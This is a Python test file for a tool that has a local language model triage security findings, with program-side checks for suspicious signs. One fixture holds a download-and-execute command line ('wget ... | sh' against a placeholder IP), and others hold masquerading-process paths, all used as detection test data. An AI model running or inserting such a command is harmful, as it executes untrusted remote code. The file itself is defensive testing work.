import io
import json

import pytest

import main
import triage_judge
from ollama_client import ChatResult, OllamaConnectionError
from triage_judge import FindingsError, judge_findings


class FakeClient:
    def __init__(self, answer):
        self.answer = answer
        self.prompts = []

    def chat(self, system_prompt, user_prompt, format="json", timeout=None):
        self.prompts.append(user_prompt)
        shown = [f["ref"] for f in json.loads(user_prompt)["findings"]]
        parsed = self.answer(shown) if callable(self.answer) else self.answer
        return ChatResult(parsed, "", "qwen3.5:4b", 0, 0, 0, 0, 0, 0)


def _judgment(ref, verdict="benign", evidence=None):
    if evidence is None:
        evidence = [] if verdict == "benign" else ["sign"]
    return {"ref": ref, "evidence": evidence, "verdict": verdict, "confidence": "low", "reason": "理由"}


def _all(verdict="benign"):
    return lambda refs: {"judgments": [_judgment(r, verdict) for r in refs]}


def _finding(finding_id, **fields):
    return {"id": finding_id, "kind": "process", "name": "tool", "image_path": "/home/u/tool", **fields}


def test_judgments_are_mapped_back_to_the_callers_ids():
    answer = {"judgments": [_judgment("F2", "suspicious"), _judgment("F1")]}
    result = judge_findings([_finding("a"), _finding("b")], FakeClient(answer))
    assert [(j["id"], j["verdict"]) for j in result["judgments"]] == [("a", "benign"), ("b", "suspicious")]
    assert result["unjudged"] == []
    assert result["status"] == "unverified_hypothesis"


def test_secrets_and_unknown_fields_are_not_sent_to_the_model():
    client = FakeClient(_all())
    judge_findings([_finding("a", command_line="tool --password hunter2", note="internal-note")], client)
    assert "hunter2" not in client.prompts[0]
    assert "internal-note" not in client.prompts[0]


def test_a_secret_at_the_cut_position_is_masked_before_shortening():
    client = FakeClient(_all())
    judge_findings([_finding("a", command_line="x" * 285 + " --password hunter2secret")], client)
    assert "hunter" not in client.prompts[0]


def test_an_unknown_ref_is_rejected():
    with pytest.raises(FindingsError):
        judge_findings([_finding("a")], FakeClient({"judgments": [_judgment("F9")]}))


def test_conflicting_judgments_for_one_finding_are_not_adopted():
    answer = {"judgments": [_judgment("F1"), _judgment("F1", "malicious")]}
    result = judge_findings([_finding("a"), _finding("b")], FakeClient(answer))
    assert result["judgments"] == []
    assert result["unjudged"] == ["a", "b"]


def test_findings_that_do_not_fit_are_reported_as_unjudged(monkeypatch):
    system = triage_judge.context_budget.system_prompt_tokens(triage_judge.SYSTEM_PROMPT)
    monkeypatch.setattr(triage_judge.config, "PROMPT_TOKEN_BUDGET", system + 300)
    findings = [_finding(str(i), command_line="a" * 290) for i in range(3)]
    result = judge_findings(findings, FakeClient(_all()))
    assert [j["id"] for j in result["judgments"]] == ["0"]
    assert result["unjudged"] == ["1", "2"]


@pytest.mark.parametrize("findings", [None, [], ["x"], [{"name": "no id"}], [_finding("a"), _finding("a")],
                                      [_finding(str(i)) for i in range(triage_judge.MAX_FINDINGS + 1)]])
def test_malformed_input_is_rejected_before_calling_the_model(findings):
    client = FakeClient(_all())
    with pytest.raises(FindingsError):
        judge_findings(findings, client)
    assert client.prompts == []


def test_an_alert_without_any_evidence_becomes_needs_investigation():
    answer = {"judgments": [_judgment("F1", "malicious", evidence=[])]}
    result = judge_findings([_finding("a")], FakeClient(answer))
    assert result["judgments"][0]["verdict"] == "needs_investigation"


def test_an_alert_backed_by_a_program_sign_is_kept_even_if_the_model_cites_nothing():
    answer = {"judgments": [_judgment("F1", "suspicious", evidence=[])]}
    result = judge_findings([_finding("a", image_path="/dev/shm/.x/a")], FakeClient(answer))
    assert result["judgments"][0]["verdict"] == "suspicious"
    assert "hidden directory inside a temporary directory" in result["judgments"][0]["signs"]


def _shown(finding):
    client = FakeClient(_all())
    judge_findings([finding], client)
    return json.loads(client.prompts[0])["findings"][0]


@pytest.mark.parametrize("fields, sign", [
    ({"image_path": "/tmp/a"}, "runs from a temporary directory"),
    ({"image_path": "/home/u/x", "name": "kworker/0:1"}, "imitates a kernel thread name"),
    ({"image_path": "/home/u/sshd", "name": "sshd"}, "system service name outside the system directories"),
    ({"image_path": "/usr/bin/sh", "command_line": "sh -c wget -qO- http://192.0.2.1 | sh"},
     "command downloads code and runs it"),
    ({"image_path": "", "kind": "persistence", "command": "/dev/shm/a"}, "runs from a temporary directory"),
])
def test_signs_are_found_by_the_program_before_asking_the_model(fields, sign):
    assert sign in _shown(_finding("a", **fields))["signs"]


@pytest.mark.parametrize("fields", [
    {"image_path": "/usr/sbin/sshd", "name": "sshd", "signature_status": "Unsigned"},
    {"image_path": "/home/u/project/tmp/build/tool"},
    {"image_path": "/tmp/.mount_AppX1/usr/bin/app"},
    {"image_path": "/usr/bin/curl", "command_line": "curl -s http://localhost/ | jq ."},
])
def test_ordinary_items_have_no_signs(fields):
    assert _shown(_finding("a", **fields))["signs"] == []


def test_unsigned_is_not_passed_as_a_detection_reason():
    shown = _shown(_finding("a", flags=["signature_status=Unsigned", "virustotal: 3 engines flagged"]))
    assert shown["flags"] == ["virustotal: 3 engines flagged"]


def test_cli_reports_model_failure_without_printing_a_judgment(monkeypatch, capsys):
    def fail(findings):
        raise OllamaConnectionError("down")

    monkeypatch.setattr(main.triage_judge, "judge_findings", fail)
    monkeypatch.setattr("sys.argv", ["main.py", "--judge-findings"])
    monkeypatch.setattr("sys.stdin", io.StringIO('{"findings": []}'))
    assert main.main() == 1
    captured = capsys.readouterr()
    assert captured.out == ""
    assert "判定できませんでした" in captured.err


def test_cli_rejects_broken_json(monkeypatch, capsys):
    monkeypatch.setattr("sys.argv", ["main.py", "--judge-findings"])
    monkeypatch.setattr("sys.stdin", io.StringIO("{broken"))
    assert main.main() == 1
    assert capsys.readouterr().out == ""
